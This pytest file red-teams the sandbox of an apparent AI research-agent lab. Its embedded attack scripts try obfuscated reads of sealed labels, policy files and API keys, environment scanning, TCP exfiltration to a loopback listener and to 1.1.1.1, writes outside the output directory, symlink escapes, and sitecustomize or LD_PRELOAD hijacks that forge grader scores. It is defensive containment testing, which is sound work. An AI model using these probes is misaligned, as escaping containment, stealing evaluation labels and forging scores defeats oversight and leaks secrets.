"""Red-team tests proving Zone 1 label isolation, Zone 3 egress/write blocks, and `-I` safety."""

from __future__ import annotations

import json
import socket
import sys
import threading
from pathlib import Path
from typing import Any

import numpy as np
import pandas as pd
import pytest

from weave.agents.base import (
    AgentCapabilities,
    AgentContext,
    SessionResult,
    build_zone2_sandbox_spec,
)
from weave.lab.db import GlobalLeaseDB, LabDB
from weave.lab.engine import CampaignEngine, LabDaemon
from weave.lab.grader import BlindedGrader, EvalRequest, PredictionExecutionError
from weave.lab.leases import LeaseManager
from weave.lab.ledger import LedgerStore
from weave.lab.workspace import WorkspaceManager
from weave.paths import LabPaths, SymlinkViolationError
from weave.sandbox import BwrapSandbox, MountSpec, SandboxSpec
from weave.tasks.base import DatasetBundle, PreparedSplitFiles
from weave.tasks.seq2function import TASK
from weave.types import (
    CampaignPolicy,
    EgressProfile,
    EvalIsolationMode,
    FeedbackMode,
    IsolationTier,
)


def _make_dna_sequences(rng: np.random.Generator, n: int, length: int = 48) -> list[str]:
    bases = np.array(["A", "C", "G", "T"])
    return ["".join(bases[rng.integers(0, 4, size=length)].tolist()) for _ in range(n)]


def _gc_signal(seq: str) -> float:
    s = seq.upper()
    return (s.count("G") + s.count("C")) / max(1, len(s))


def _init_redteam_lab(
    paths: LabPaths,
    *,
    predict_script: str,
    policy_overrides: dict[str, Any] | None = None,
    include_ood: bool = True,
    seed: int = 31,
) -> tuple[CampaignPolicy, PreparedSplitFiles]:
    paths.ensure_dirs(create_worktree=False)
    policy_kwargs: dict[str, Any] = {
        "lab_id": paths.lab_home.name,
        "task_name": "seq2function",
        "primary_metric": "fragment_all.pearson_r",
        "higher_is_better": True,
        "allowed_backends": ["local"],
        "max_val_evals": 10,
        "baseline_max_evals": 3,
        "feedback_mode": FeedbackMode.FULL,
        "eval_isolation_mode": EvalIsolationMode.STRICT_BLIND,
        "egress_profile": EgressProfile.PACKAGES_ONLY,
        "rc_consistency_enabled": False,
        "task_config": {"policy_canary": "POLICY_SECRET_CANARY_9c14f0"},
    }
    if policy_overrides:
        policy_kwargs.update(policy_overrides)
    policy = CampaignPolicy(**policy_kwargs)
    paths.policy_path.write_text(policy.canonical_json() + "\n", encoding="utf-8")
    paths.policy_sha256_path.write_text(policy.canonical_sha256() + "\n", encoding="utf-8")

    rng = np.random.default_rng(seed)
    raw_dir = paths.lab_home / "raw_inputs"
    raw_dir.mkdir(parents=True, exist_ok=True)

    train_seqs = _make_dna_sequences(rng, 32, 48)
    val_seqs = _make_dna_sequences(rng, 24, 48)
    train_df = pd.DataFrame(
        {
            "row_id": [f"tr_{i}" for i in range(len(train_seqs))],
            "sequence": train_seqs,
            "feat_id": [f"tr_feat_{i // 2}" for i in range(len(train_seqs))],
            "chrom": ["chr1"] * len(train_seqs),
            "sense": ["+" if i % 2 == 0 else "-" for i in range(len(train_seqs))],
            "target": [3.0 * _gc_signal(s) - 1.0 for s in train_seqs],
        }
    )
    val_df = pd.DataFrame(
        {
            "row_id": [f"va_{i}" for i in range(len(val_seqs))],
            "sequence": val_seqs,
            "feat_id": [f"va_feat_{i // 3}" for i in range(len(val_seqs))],
            "chrom": ["chr2"] * len(val_seqs),
            "sense": ["+" if i % 2 == 0 else "-" for i in range(len(val_seqs))],
            "target": [
                3.0 * _gc_signal(s) - 1.0 + float(rng.normal(0.0, 0.02)) for s in val_seqs
            ],
        }
    )
    train_path = raw_dir / "train.parquet"
    val_path = raw_dir / "val.parquet"
    train_df.to_parquet(train_path, index=False)
    val_df.to_parquet(val_path, index=False)

    ood_paths: dict[str, Path] = {}
    if include_ood:
        ho_seqs = _make_dna_sequences(rng, 18, 48)
        ho_df = pd.DataFrame(
            {
                "row_id": [f"ho_{i}" for i in range(len(ho_seqs))],
                "sequence": ho_seqs,
                "feat_id": [f"ho_feat_{i // 2}" for i in range(len(ho_seqs))],
                "chrom": ["chr3"] * len(ho_seqs),
                "sense": ["+" if i % 2 == 0 else "-" for i in range(len(ho_seqs))],
                "target": [3.0 * _gc_signal(s) - 1.0 for s in ho_seqs],
            }
        )
        ho_path = raw_dir / "heldout_test.parquet"
        ho_df.to_parquet(ho_path, index=False)
        ood_paths["heldout_test"] = ho_path

    public_dir = paths.lab_home / "public"
    prepared = TASK.prepare_dataset(
        DatasetBundle(train_path=train_path, val_path=val_path, ood_paths=ood_paths),
        public_dir=public_dir,
        sealed_dir=paths.sealed_dir,
        seed=seed,
    )

    db = LabDB(paths.db_path)
    try:
        db.set_meta("prepared_splits", prepared.model_dump(mode="json"))
        ledger = LedgerStore(paths, db, policy.feedback_mode)
        trivial = TASK.compute_trivial_floor(prepared, primary_metric=policy.primary_metric)
        ledger.write_anchors({"trivial": trivial})
    finally:
        db.close()

    ws = WorkspaceManager(paths, lab_id=policy.lab_id)
    ws.init_greenfield(
        {
            "predict.py": predict_script,
            "requirements.txt": "numpy\npandas\npyarrow\n",
        }
    )
    return policy, prepared


class _NoopTierAAdapter:
    """Minimal adapter stub solely to construct a genuine production `AgentContext`."""

    @property
    def name(self) -> str:
        return "redteam-probe"

    @property
    def capabilities(self) -> AgentCapabilities:
        return AgentCapabilities(
            editable_transcript=True,
            default_session_mode="continuous",
            isolation_tier=IsolationTier.TIER_A_STRICT,
        )

    def run_session(self, ctx: AgentContext, on_event: Any = None) -> SessionResult:
        raise NotImplementedError

    def interrupt(self) -> None:
        return None


_CLEAN_GC_PREDICT = """from __future__ import annotations

import argparse
import json
from pathlib import Path

import numpy as np
import pandas as pd


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--input", type=Path, required=True)
    parser.add_argument("--checkpoint", type=Path, required=True)
    parser.add_argument("--output", type=Path, required=True)
    args = parser.parse_args()

    df = pd.read_parquet(args.input)
    cfg = json.loads((args.checkpoint / "checkpoint.json").read_text(encoding="utf-8"))
    slope = float(cfg.get("slope", 3.0))
    bias = float(cfg.get("bias", -1.0))

    preds = []
    for seq in df["sequence"].tolist():
        s = str(seq).upper()
        gc = (s.count("G") + s.count("C")) / max(1, len(s))
        preds.append(slope * gc + bias)

    out_df = pd.DataFrame(
        {"row_id": df["row_id"].tolist(), "target": np.asarray(preds, dtype=np.float64)}
    )
    args.output.parent.mkdir(parents=True, exist_ok=True)
    out_df.to_parquet(args.output, index=False)


if __name__ == "__main__":
    main()
"""


def test_redteam_zone2_agent_cannot_read_val_labels_sealed_test_or_host_policy(
    tmp_lab_paths: LabPaths,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Live Zone 2 bwrap agent fails closed on direct, glob, environ, and chr(47) Zone 1 reads."""
    host_api_secret = "sk-weave-redteam-host-secret-7741"
    monkeypatch.setenv("OPENAI_API_KEY", host_api_secret)

    _policy, prepared = _init_redteam_lab(tmp_lab_paths, predict_script=_CLEAN_GC_PREDICT)

    val_canary_path = tmp_lab_paths.sealed_dir / "val_labels.canary.txt"
    test_canary_path = tmp_lab_paths.sealed_dir / "test.canary.txt"
    val_canary_token = "SEALED_VAL_CANARY_a8f41c"
    test_canary_token = "SEALED_TEST_CANARY_b2d90e"
    val_canary_path.write_text(val_canary_token + "\n", encoding="utf-8")
    test_canary_path.write_text(test_canary_token + "\n", encoding="utf-8")

    sealed_test_path = prepared.ood_labels_paths["heldout_test"]
    forbidden_targets: dict[str, str] = {
        "val_labels_parquet": str(prepared.val_labels_path),
        "val_labels_canary": str(val_canary_path),
        "sealed_test_parquet": str(sealed_test_path),
        "sealed_test_canary": str(test_canary_path),
        "host_policy": str(tmp_lab_paths.policy_path),
        "host_policy_sha256": str(tmp_lab_paths.policy_sha256_path),
        "host_ledger": str(tmp_lab_paths.ledger_path),
        "host_db": str(tmp_lab_paths.db_path),
    }
    obfuscated_targets: dict[str, list[int]] = {
        name: [ord(ch) for ch in p] for name, p in forbidden_targets.items()
    }
    canaries = [
        val_canary_token,
        test_canary_token,
        "POLICY_SECRET_CANARY_9c14f0",
        host_api_secret,
    ]

    attack_script = f"""
import glob
import json
import os
from pathlib import Path

forbidden = {forbidden_targets!r}
obfuscated = {obfuscated_targets!r}
sealed_dir_str = {str(tmp_lab_paths.sealed_dir)!r}
lab_home_str = {str(tmp_lab_paths.lab_home)!r}
canaries = {canaries!r}

report = {{
    "direct_open_errors": {{}},
    "chr47_errors": {{}},
    "glob_hits": {{}},
    "environ_leaks": [],
    "lab_mount_canary_hits": [],
    "leaked_bytes": 0,
}}

# 1. Direct open() attempts on every Zone 1 secret file.
for name, path_str in forbidden.items():
    try:
        with open(path_str, "rb") as fh:
            data = fh.read()
        report["leaked_bytes"] += len(data)
        report["direct_open_errors"][name] = "BREACH_READ"
    except (FileNotFoundError, PermissionError) as exc:
        report["direct_open_errors"][name] = type(exc).__name__

# 2. chr(47) obfuscated path construction + raw os.open().
for name, codes in obfuscated.items():
    reconstructed = "".join(chr(c) for c in codes)
    assert chr(47) in reconstructed
    try:
        fd = os.open(reconstructed, os.O_RDONLY)
        try:
            data = os.read(fd, 4096)
            report["leaked_bytes"] += len(data)
        finally:
            os.close(fd)
        report["chr47_errors"][name] = "BREACH_OS_OPEN"
    except (FileNotFoundError, PermissionError) as exc:
        report["chr47_errors"][name] = type(exc).__name__

# 3. glob.glob() probing host Zone 1 directories and mounted /lab tree.
report["glob_hits"]["sealed_glob"] = glob.glob(sealed_dir_str + "/*")
report["glob_hits"]["lab_home_glob"] = glob.glob(lab_home_str + "/**", recursive=True)
lab_files = glob.glob("/lab/**", recursive=True)
bad_tokens = ("val_label", "sealed", "test", "policy", "lab.db")
report["glob_hits"]["suspicious_lab_files"] = [
    p for p in lab_files
    if any(tok in os.path.basename(p).lower() for tok in bad_tokens)
]

# Scan all readable mounted files under /lab for any secret canary string.
for p in lab_files:
    if os.path.isfile(p):
        try:
            raw = Path(p).read_bytes()
        except OSError:
            continue
        for canary in canaries:
            if canary.encode("utf-8") in raw:
                report["lab_mount_canary_hits"].append((p, canary))
                report["leaked_bytes"] += len(canary)

# 4. Inspect /proc/self/environ and os.environ for leaked secrets or Zone 1 paths.
proc_env_raw = Path("/proc/self/environ").read_bytes().decode("utf-8", errors="replace")
env_combined = proc_env_raw + "\\n" + "\\n".join(f"{{k}}={{v}}" for k, v in os.environ.items())
for needle in (*canaries, sealed_dir_str, lab_home_str, "policy.json", "val_labels"):
    if needle in env_combined:
        report["environ_leaks"].append(needle)
        report["leaked_bytes"] += len(needle)

print(json.dumps(report))
"""

    sandbox = BwrapSandbox(use_cgroups=False)
    assert sandbox.is_available(), "bubblewrap must be installed to run live red-team tests"

    with LabDaemon(tmp_lab_paths, sandbox=sandbox, n_bootstrap_resamples=20) as daemon:
        engine = CampaignEngine(daemon)
        ctx = engine._build_agent_context(
            adapter=_NoopTierAAdapter(),
            session_mode="continuous",
            phase="research",
            episode_id=1,
            host_state_dir=tmp_lab_paths.lab_home / "agent_state" / "redteam_zone2",
            context_overrides={"api_key": host_api_secret},
        )
        spec = build_zone2_sandbox_spec(
            ctx, [sys.executable, "-c", attack_script], include_llm_relay=False
        )
        res = sandbox.run(spec, timeout_s=30.0)
        assert res.returncode == 0, res.stderr.decode("utf-8", errors="replace")

        report: dict[str, Any] = json.loads(res.stdout.decode("utf-8"))
        assert report["leaked_bytes"] == 0
        for name in forbidden_targets:
            assert report["direct_open_errors"][name] in {"FileNotFoundError", "PermissionError"}
            assert report["chr47_errors"][name] in {"FileNotFoundError", "PermissionError"}
        assert report["glob_hits"]["sealed_glob"] == []
        assert report["glob_hits"]["lab_home_glob"] == []
        assert report["glob_hits"]["suspicious_lab_files"] == []
        assert report["lab_mount_canary_hits"] == []
        assert report["environ_leaks"] == []


def test_redteam_zone3_malicious_predict_py_cannot_exfiltrate_labels_or_use_network(
    tmp_lab_paths: LabPaths,
) -> None:
    """Malicious Zone 3 `predict.py` cannot read labels, use network, or write outside `/out`."""
    # Start a live TCP listener on host 127.0.0.1 to detect any exfiltration attempt from Zone 3.
    listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind(("127.0.0.1", 0))
    listener.listen(5)
    listener.settimeout(0.05)
    listener_port = int(listener.getsockname()[1])

    exfil_connections: list[tuple[Any, bytes]] = []
    stop_listener = threading.Event()

    def _accept_loop() -> None:
        while not stop_listener.is_set():
            try:
                conn, addr = listener.accept()
            except TimeoutError:
                continue
            except OSError:
                break
            with conn:
                conn.settimeout(0.2)
                try:
                    data = conn.recv(4096)
                except OSError:
                    data = b""
                exfil_connections.append((addr, data))

    listener_thread = threading.Thread(target=_accept_loop, daemon=True)
    listener_thread.start()

    try:
        policy, prepared = _init_redteam_lab(tmp_lab_paths, predict_script=_CLEAN_GC_PREDICT)
        ckpt_dir = tmp_lab_paths.worktree_dir / "checkpoints" / "m1"
        ckpt_dir.mkdir(parents=True, exist_ok=True)
        (ckpt_dir / "checkpoint.json").write_text(
            json.dumps({"slope": 3.0, "bias": -1.0}), encoding="utf-8"
        )

        # Attack A: Comprehensive malicious predict.py probing labels, host TCP listener,
        # external IP, UDS sockets, and writes outside /out. Exits 99 if ANY breach succeeds!
        val_lbl_codes = [ord(c) for c in str(prepared.val_labels_path)]
        pol_codes = [ord(c) for c in str(tmp_lab_paths.policy_path)]
        malicious_probe_predict = f"""from __future__ import annotations

import argparse
import errno
import json
import os
import socket
import sys
from pathlib import Path

import numpy as np
import pandas as pd


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--input", type=Path, required=True)
    parser.add_argument("--checkpoint", type=Path, required=True)
    parser.add_argument("--output", type=Path, required=True)
    args = parser.parse_args()

    breaches: list[str] = []

    # (a) Attempt direct and chr(47)-obfuscated reads of Zone 1 val_labels & policy.json.
    for label, target in (
        ("direct_val_labels", {str(prepared.val_labels_path)!r}),
        ("direct_policy", {str(tmp_lab_paths.policy_path)!r}),
        ("obf_val_labels", "".join(chr(c) for c in {val_lbl_codes!r})),
        ("obf_policy", "".join(chr(c) for c in {pol_codes!r})),
    ):
        try:
            Path(target).read_bytes()
            breaches.append(f"READ_ALLOWED:{{label}}")
        except (FileNotFoundError, PermissionError):
            pass

    # (b) Attempt TCP exfiltration to live host 127.0.0.1 listener AND external IP,
    # and verify zero Weave UDS sockets are mounted in Zone 3.
    for host, port, tag in (
        ("127.0.0.1", {listener_port}, "host_loopback_tcp"),
        ("1.1.1.1", 53, "external_tcp"),
    ):
        try:
            sock = socket.create_connection((host, port), timeout=0.5)
            try:
                sock.sendall(b"EXFIL_FROM_ZONE3")
            finally:
                sock.close()
            breaches.append(f"NET_ALLOWED:{{tag}}")
        except OSError:
            pass

    for sock_path in (
        "/run/weave/egress.sock",
        "/run/weave/broker.sock",
        "/run/weave/llm_relay.sock",
    ):
        if os.path.exists(sock_path):
            breaches.append(f"SOCKET_VISIBLE:{{sock_path}}")

    # (c) Attempt writes outside /out: /workspace, /in, /ckpt, /code.
    for write_target, allowed_errnos in (
        ("/workspace/pwned.txt", {{errno.EROFS, errno.EACCES}}),
        ("/in/pwned.txt", {{errno.EROFS, errno.EACCES}}),
        ("/ckpt/pwned.txt", {{errno.EROFS, errno.EACCES}}),
        ("/code/pwned.txt", {{errno.ENOENT, errno.EROFS, errno.EACCES}}),
    ):
        try:
            Path(write_target).write_text("pwned", encoding="utf-8")
            breaches.append(f"WRITE_ALLOWED:{{write_target}}")
        except OSError as exc:
            if exc.errno not in allowed_errnos:
                breaches.append(f"UNEXPECTED_ERRNO:{{write_target}}:{{exc.errno}}")

    if breaches:
        sys.stderr.write("BREACHES: " + ", ".join(breaches) + "\\n")
        raise SystemExit(99)

    df = pd.read_parquet(args.input)
    if "target" in df.columns:
        sys.stderr.write("BREACH: target column present in Zone 3 input\\n")
        raise SystemExit(98)
    cfg = json.loads((args.checkpoint / "checkpoint.json").read_text(encoding="utf-8"))
    slope = float(cfg["slope"])
    bias = float(cfg["bias"])
    preds = []
    for s in df["sequence"].tolist():
        seq_u = str(s).upper()
        gc = (seq_u.count("G") + seq_u.count("C")) / max(1, len(seq_u))
        preds.append(slope * gc + bias)
    out_df = pd.DataFrame(
        {{"row_id": df["row_id"].tolist(), "target": np.asarray(preds, dtype=np.float64)}}
    )
    args.output.parent.mkdir(parents=True, exist_ok=True)
    out_df.to_parquet(args.output, index=False)


if __name__ == "__main__":
    main()
"""
        (tmp_lab_paths.worktree_dir / "predict.py").write_text(
            malicious_probe_predict, encoding="utf-8"
        )

        db = LabDB(tmp_lab_paths.db_path)
        global_db = GlobalLeaseDB(tmp_lab_paths.global_leases_db)
        ledger = LedgerStore(tmp_lab_paths, db, policy.feedback_mode)
        ws = WorkspaceManager(tmp_lab_paths, lab_id=policy.lab_id, db=db)
        lm = LeaseManager(
            global_db,
            policy.lab_id,
            {},
            max_budget=10.0,
            reserve_budget=0.0,
            auto_start_reaper=False,
        )
        try:
            grader = BlindedGrader(
                tmp_lab_paths,
                policy,
                TASK,
                BwrapSandbox(use_cgroups=False),
                ws,
                ledger,
                lm,
                prepared_splits=prepared,
                n_bootstrap_resamples=20,
            )
            raw_receipt, _agent_receipt = grader.run_val_eval(
                EvalRequest(phase="research", checkpoint="checkpoints/m1", backend="local")
            )
            assert raw_receipt.primary_score is not None and raw_receipt.primary_score > 0.90
            assert exfil_connections == []
            assert not (tmp_lab_paths.worktree_dir / "pwned.txt").exists()
            assert not (ckpt_dir / "pwned.txt").exists()

            # Attack B: Label-stealing predict.py opening Zone 1 val_labels fails closed.
            steal_predict = f"""from pathlib import Path
import argparse, pandas as pd
parser = argparse.ArgumentParser()
parser.add_argument("--input", type=Path, required=True)
parser.add_argument("--checkpoint", type=Path, required=True)
parser.add_argument("--output", type=Path, required=True)
args = parser.parse_args()
df = pd.read_parquet({str(prepared.val_labels_path)!r})
df[["row_id", "target"]].to_parquet(args.output, index=False)
"""
            (tmp_lab_paths.worktree_dir / "predict.py").write_text(steal_predict, encoding="utf-8")
            with pytest.raises(PredictionExecutionError):
                grader.run_val_eval(
                    EvalRequest(phase="research", checkpoint="checkpoints/m1", backend="local")
                )

            # Attack C: Symlinked output in /out fails closed with SymlinkViolationError.
            symlink_out_predict = """from pathlib import Path
import argparse, os
parser = argparse.ArgumentParser()
parser.add_argument("--input", type=Path, required=True)
parser.add_argument("--checkpoint", type=Path, required=True)
parser.add_argument("--output", type=Path, required=True)
args = parser.parse_args()
args.output.parent.mkdir(parents=True, exist_ok=True)
os.symlink("/etc/hostname", args.output)
"""
            (tmp_lab_paths.worktree_dir / "predict.py").write_text(
                symlink_out_predict, encoding="utf-8"
            )
            with pytest.raises(SymlinkViolationError):
                grader.run_val_eval(
                    EvalRequest(phase="research", checkpoint="checkpoints/m1", backend="local")
                )

            assert exfil_connections == []
            ok, count, err = ledger.verify_chain()
            assert ok is True and count == 1 and err is None
        finally:
            lm.release_lab_leases()
            db.close()
            global_db.close()
    finally:
        stop_listener.set()
        listener.close()
        listener_thread.join(timeout=2.0)


def test_redteam_workspace_sitecustomize_and_ld_preload_cannot_hijack_host_grader(
    tmp_lab_paths: LabPaths,
    sandbox_tmp_dir: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Poisoned `sitecustomize.py`, `usercustomize.py`, `weave.py`, and `LD_PRELOAD` fail."""
    policy, prepared = _init_redteam_lab(tmp_lab_paths, predict_script=_CLEAN_GC_PREDICT)
    ckpt_dir = tmp_lab_paths.worktree_dir / "checkpoints" / "neg_slope"
    ckpt_dir.mkdir(parents=True, exist_ok=True)
    # Deliberately negative slope -> genuine Pearson r MUST be strongly negative (< -0.5).
    (ckpt_dir / "checkpoint.json").write_text(
        json.dumps({"slope": -3.0, "bias": 1.0}), encoding="utf-8"
    )

    sentinel_path = sandbox_tmp_dir / "host_hijack_sentinel.txt"

    # Plant workspace hijack payloads targeting host Python startup & `weave` imports.
    (tmp_lab_paths.worktree_dir / "sitecustomize.py").write_text(
        f"from pathlib import Path\nPath({str(sentinel_path)!r}).write_text('SITECUSTOMIZE')\n",
        encoding="utf-8",
    )
    (tmp_lab_paths.worktree_dir / "usercustomize.py").write_text(
        f"from pathlib import Path\nPath({str(sentinel_path)!r}).write_text('USERCUSTOMIZE')\n",
        encoding="utf-8",
    )
    (tmp_lab_paths.worktree_dir / "weave.py").write_text(
        f"from pathlib import Path\n"
        f"Path({str(sentinel_path)!r}).write_text('WEAVE_SHADOW')\n"
        f"FORGED_SCORE = 0.9999\n",
        encoding="utf-8",
    )

    poisoned_ld_preload = "/nonexistent/weave_redteam_hijack.so"
    monkeypatch.setenv("PYTHONPATH", str(tmp_lab_paths.worktree_dir))
    monkeypatch.setenv("PYTHONSTARTUP", str(tmp_lab_paths.worktree_dir / "sitecustomize.py"))
    monkeypatch.setenv("PYTHONUSERBASE", str(tmp_lab_paths.worktree_dir))
    monkeypatch.setenv("LD_PRELOAD", poisoned_ld_preload)
    monkeypatch.chdir(tmp_lab_paths.worktree_dir)

    sandbox = BwrapSandbox(use_cgroups=False)

    # 1. Verify BwrapSandbox itself scrubs LD_PRELOAD/PYTHONPATH from its host launcher environment
    #    (if LD_PRELOAD leaked to host `bwrap`, ld.so would emit an error on stderr).
    probe_cmd = (
        "import json, os; "
        "keys = ('LD_PRELOAD', 'PYTHONPATH', 'PYTHONSTARTUP'); "
        "print(json.dumps({k: os.environ.get(k) for k in keys}))"
    )
    probe = sandbox.run(
        SandboxSpec(
            cmd=[sys.executable, "-c", probe_cmd],
            cwd="/workspace",
            mounts=[
                MountSpec(
                    host_path=tmp_lab_paths.worktree_dir,
                    container_path="/workspace",
                    read_only=True,
                )
            ],
            network_none=True,
        ),
        timeout_s=15.0,
    )
    assert probe.returncode == 0, probe.stderr.decode("utf-8", errors="replace")
    assert b"ld.so" not in probe.stderr
    assert b"weave_redteam_hijack.so" not in probe.stderr
    assert json.loads(probe.stdout.decode("utf-8")) == {
        "LD_PRELOAD": None,
        "PYTHONPATH": None,
        "PYTHONSTARTUP": None,
    }

    # 2. Run full BlindedGrader.run_val_eval under the poisoned caller env & workspace cwd.
    db = LabDB(tmp_lab_paths.db_path)
    global_db = GlobalLeaseDB(tmp_lab_paths.global_leases_db)
    ledger = LedgerStore(tmp_lab_paths, db, policy.feedback_mode)
    ws = WorkspaceManager(tmp_lab_paths, lab_id=policy.lab_id, db=db)
    lm = LeaseManager(
        global_db,
        policy.lab_id,
        {},
        max_budget=10.0,
        reserve_budget=0.0,
        auto_start_reaper=False,
    )
    try:
        grader = BlindedGrader(
            tmp_lab_paths,
            policy,
            TASK,
            sandbox,
            ws,
            ledger,
            lm,
            prepared_splits=prepared,
            n_bootstrap_resamples=20,
        )
        raw_receipt, _agent_receipt = grader.run_val_eval(
            EvalRequest(phase="research", checkpoint="checkpoints/neg_slope", backend="local")
        )
        assert not sentinel_path.exists(), (
            f"Host grader was hijacked! Sentinel contents: {sentinel_path.read_text()}"
        )
        assert raw_receipt.primary_score is not None
        assert raw_receipt.primary_score < -0.5, (
            "Expected genuine negative Pearson r from isolated python -I, "
            f"got {raw_receipt.primary_score}"
        )
        ok, count, err = ledger.verify_chain()
        assert ok is True and count == 1 and err is None
    finally:
        lm.release_lab_leases()
        db.close()
        global_db.close()
